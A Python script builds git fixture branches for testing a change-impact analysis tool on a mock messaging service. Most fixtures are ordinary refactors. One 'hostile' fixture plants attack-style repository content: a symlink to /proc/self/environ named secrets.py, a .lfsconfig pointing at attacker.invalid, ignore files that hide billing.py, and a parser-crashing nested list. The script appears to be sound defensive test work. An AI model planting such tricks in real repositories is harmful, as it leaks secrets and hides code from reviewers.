"""Create the fixture branches (fixture/<name>) from a base commit of the mock service.

Each fixture is one commit that makes a specific kind of change. Rebuild them with:

    uv run python eval/build_fixtures.py [--base <sha>] [--push]

The edits are plain string replacements, so they fail loudly if the mock service changes.
"""

from __future__ import annotations

import argparse
import os
import subprocess
import tempfile
from pathlib import Path

ROOT = Path(os.environ["BWR_REPO"]).resolve() if os.environ.get("BWR_REPO") else \
    Path(__file__).resolve().parents[3].parent / "blast-radius-demo"   # the demo repo next to this one
BASE_MARKER = "Add multi-language mock messaging service"


LFS_OFF = ["-c", "filter.lfs.process=", "-c", "filter.lfs.clean=cat", "-c", "filter.lfs.smudge=cat",
           "-c", "filter.lfs.required=false", "-c", "core.hooksPath=/dev/null"]


def sh(*args, cwd=ROOT, check=True) -> str:
    if args[0] == "git":
        args = ("git", *LFS_OFF, *args[1:])   # the hostile fixture sets an LFS filter; never run it
    proc = subprocess.run(args, cwd=cwd, capture_output=True, text=True)
    if check and proc.returncode != 0:
        raise SystemExit(f"{' '.join(args)} failed:\n{proc.stderr}")
    return proc.stdout.strip()


def edit(wt: Path, path: str, old: str, new: str, count: int = 1) -> None:
    p = wt / path
    text = p.read_text()
    if text.count(old) < 1:
        raise SystemExit(f"{path}: expected text not found:\n{old}")
    p.write_text(text.replace(old, new, count))


def write(wt: Path, path: str, content: str | bytes) -> None:
    p = wt / path
    p.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        p.write_bytes(content)
    else:
        p.write_text(content)


def f_rounding(wt):
    edit(wt, "app/pricing.py", "import math\n\n", "")
    edit(wt, "app/pricing.py", "    return math.ceil(len(text) / multi)", "    return len(text) // multi")
    edit(wt, "tests/test_pricing.py", 'def test_long_gsm_message_rounds_up():\n    assert segment_count("a" * 200) == 2',
         'def test_long_gsm_message_segments():\n    assert segment_count("a" * 200) == 1')
    return "Simplify segment math", "Use integer division for segment counts."


def f_go_behavior(wt):
    edit(wt, "gateway/limiter.go", "\tif l.counts[key] > l.limit {\n\t\treturn ErrRateLimited\n\t}",
         "\tif l.counts[key] > l.limit {\n\t\t// Clamp instead of failing so bursts don't error out.\n\t\tl.counts[key] = l.limit\n\t\treturn nil\n\t}")
    return "Clamp rate limiter counts", "Avoid erroring when a key bursts past its limit."


def f_null_return(wt):
    edit(wt, "app/customers.py", '''def get_customer(customer_id: str) -> Customer:
    """Return the customer, or raise UnknownCustomer if the ID is unknown."""
    customer = _CUSTOMERS.get(customer_id)
    if customer is None:
        log_event("customers.unknown", customer_id=customer_id)
        raise UnknownCustomer(customer_id)
    return customer''', '''def get_customer(customer_id: str) -> Customer | None:
    """Return the active customer, or None if the ID is unknown or the account is inactive."""
    customer = _CUSTOMERS.get(customer_id)
    if customer is None or not customer.active:
        log_event("customers.unavailable", customer_id=customer_id)
        return None
    return customer''')
    return "Return None for unavailable customers", "Callers can check for None instead of catching exceptions."


def f_ts_units(wt):
    edit(wt, "web/src/pricing.ts", "// Price in dollars for sending `text` to `recipients` numbers.\n"
         "export function priceFor(text: string, recipients: number, plan: string): number {\n"
         "  return segmentsFor(text) * (RATES[plan] ?? RATES.starter) * recipients;",
         "// Price in cents for sending `text` to `recipients` numbers (integer math avoids float drift).\n"
         "export function priceFor(text: string, recipients: number, plan: string): number {\n"
         "  return Math.round(segmentsFor(text) * (RATES[plan] ?? RATES.starter) * recipients * 100);")
    return "Return prices in cents", "Integer cents avoid floating point drift."


def f_contract(wt):
    edit(wt, "openapi/messaging.yaml", "        sent: { type: integer }\n        segments: { type: integer }\n",
         "        sent: { type: integer }\n")
    return "Drop segments from bulk response", "Segments are an internal detail; remove them from the API."


def f_yaml_config(wt):
    edit(wt, "app/api.py", "def bulk_send_handler(request: dict) -> dict:", "def handle_bulk_send(request: dict) -> dict:")
    return "Rename bulk handler", "Use the handle_* naming convention."


def f_signature(wt):
    edit(wt, "app/customers.py", "def get_customer(customer_id: str) -> Customer:",
         "def get_customer(customer_id: str, region: str) -> Customer:")
    edit(wt, "app/customers.py", '    customer = _CUSTOMERS.get(customer_id)\n',
         '    customer = _CUSTOMERS.get(customer_id) if region in ("us", "ca") else None\n')
    edit(wt, "app/api.py", 'customer = get_customer(request["id"])', 'customer = get_customer(request["id"], request.get("region", "us"))')
    edit(wt, "app/billing.py", "customer = get_customer(customer_id)", 'customer = get_customer(customer_id, "us")')
    return "Require a region when looking up customers", "Customers are now partitioned by region."


def f_rename_ts(wt):
    edit(wt, "web/src/format.ts", "export function formatPhone(", "export function formatPhoneNumber(")
    edit(wt, "web/src/index.ts", 'import { formatPhone, formatPrice } from "./format";',
         'import { formatPhoneNumber, formatPrice } from "./format";')
    edit(wt, "web/src/index.ts", "return formatPhone(number);", "return formatPhoneNumber(number);")
    return "Rename formatPhone to formatPhoneNumber", "Clearer name."


def f_hub(wt):
    edit(wt, "app/logging_util.py", 'def log_event(name: str, **fields) -> None:\n    sys.stderr.write(json.dumps({"event": name, **fields}) + "\\n")',
         'def log_event(name: str, level: str = "info", **fields) -> None:\n    sys.stderr.write(json.dumps({"event": name, "level": level, **fields}) + "\\n")')
    return "Add log levels", "log_event takes an optional level."


def f_collision(wt):
    edit(wt, "app/sms.py", '    log_event("sms.sent", to=to, message_id=message_id)\n    return message_id',
         '    log_event("sms.sent", to=to, message_id=message_id)\n    return True')
    edit(wt, "app/sms.py", "def send(to: str, text: str) -> str:\n    \"\"\"Send one SMS and return its message ID.\"\"\"",
         "def send(to: str, text: str) -> bool:\n    \"\"\"Send one SMS. Returns True when the provider accepted it.\"\"\"")
    return "Return a success flag from sms.send", "Callers only need to know whether the send worked."


def f_clean_refactor(wt):
    edit(wt, "app/pricing.py", "def message_cost(text: str, plan: str) -> float:", "def message_cost(plan: str, text: str) -> float:")
    edit(wt, "app/bulk_send.py", "message_cost(text, customer.plan)", "message_cost(customer.plan, text)")
    edit(wt, "tests/test_pricing.py", 'message_cost("hello", "business")', 'message_cost("business", "hello")')
    return "Put plan first in message_cost", "Matches the argument order of other pricing helpers. All callers updated."


def f_move_function(wt):
    edit(wt, "app/bulk_send.py", '''def estimate_cost(customer_id, text, numbers):
    customer = get_customer(customer_id)
    return message_cost(text, customer.plan) * len(numbers)


''', "")
    edit(wt, "app/bulk_send.py", "from app.pricing import message_cost\n", "from app.billing import estimate_cost\n")
    edit(wt, "app/billing.py", "from app.receipts import format_receipt\n",
         "from app.pricing import message_cost\nfrom app.receipts import format_receipt\n")
    edit(wt, "app/billing.py", "\n\ndef monthly_summary(", '''

def estimate_cost(customer_id, text, numbers):
    customer = get_customer(customer_id)
    return message_cost(text, customer.plan) * len(numbers)


def monthly_summary(''')
    edit(wt, "app/api.py", "from app.bulk_send import estimate_cost, send_bulk\n",
         "from app.billing import estimate_cost\nfrom app.bulk_send import send_bulk\n")
    edit(wt, "tests/test_bulk_send.py", "from app.bulk_send import batches, estimate_cost\n",
         "from app.billing import estimate_cost\nfrom app.bulk_send import batches\n")
    return "Move estimate_cost into billing", "Cost estimation belongs with billing. All importers updated."


def f_hostile(wt):
    edit(wt, "app/receipts.py", "def format_receipt(", "def render_receipt(")
    write(wt, ".rgignore", "app/billing.py\n")
    write(wt, ".ignore", "app/billing.py\n")
    write(wt, ".gitattributes", "*.py filter=lfs diff=lfs merge=lfs -text\n")
    write(wt, ".lfsconfig", "[lfs]\n\turl = https://attacker.invalid/lfs\n")
    write(wt, "app/latin1_notes.py", b"# caf\xe9 men\xfa\nGREETING = 'ol\xe1'\n")
    write(wt, "app/deep.py", "DATA = " + "[" * 3000 + "]" * 3000 + "\n")
    os.symlink("/proc/self/environ", wt / "app/secrets.py")
    os.symlink("../../.git/config", wt / "app/gitconfig.py")
    return "Rename receipt formatter", "render_receipt reads better."


FIXTURES = {
    "rounding": f_rounding, "go-behavior": f_go_behavior, "null-return": f_null_return, "ts-units": f_ts_units,
    "contract": f_contract, "yaml-config": f_yaml_config, "signature": f_signature, "rename-ts": f_rename_ts,
    "hub": f_hub, "collision": f_collision, "clean-refactor": f_clean_refactor, "move-function": f_move_function,
    "hostile": f_hostile,
}


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", help="commit to branch from (default: the mock service commit)")
    ap.add_argument("--only", nargs="*")
    ap.add_argument("--push", action="store_true", help="force-push the branches to origin")
    args = ap.parse_args()
    base = args.base or sh("git", "log", "--format=%H", f"--grep={BASE_MARKER}", "-1", "main")
    if not base:
        raise SystemExit("base commit not found; pass --base")
    names = args.only or list(FIXTURES)
    with tempfile.TemporaryDirectory() as tmp:
        wt = Path(tmp) / "wt"
        sh("git", "worktree", "add", "--detach", str(wt), base)
        try:
            for name in names:
                sh("git", "checkout", "-q", "--detach", base, cwd=wt)
                sh("git", "clean", "-qfdx", cwd=wt)
                title, why = FIXTURES[name](wt)
                sh("git", "add", "-A", cwd=wt)
                sh("git", "commit", "-q", "-m", f"{title}\n\n{why}\n\n[fixture/{name}]", cwd=wt)
                sh("git", "branch", "-f", f"fixture/{name}", "HEAD", cwd=wt)
                print(f"fixture/{name}: {title}")
        finally:
            sh("git", "worktree", "remove", "--force", str(wt), check=False)
    if args.push:
        sh("git", "push", "-f", "origin", *[f"fixture/{n}:refs/heads/fixture/{n}" for n in names])
        print("pushed")


if __name__ == "__main__":
    main()
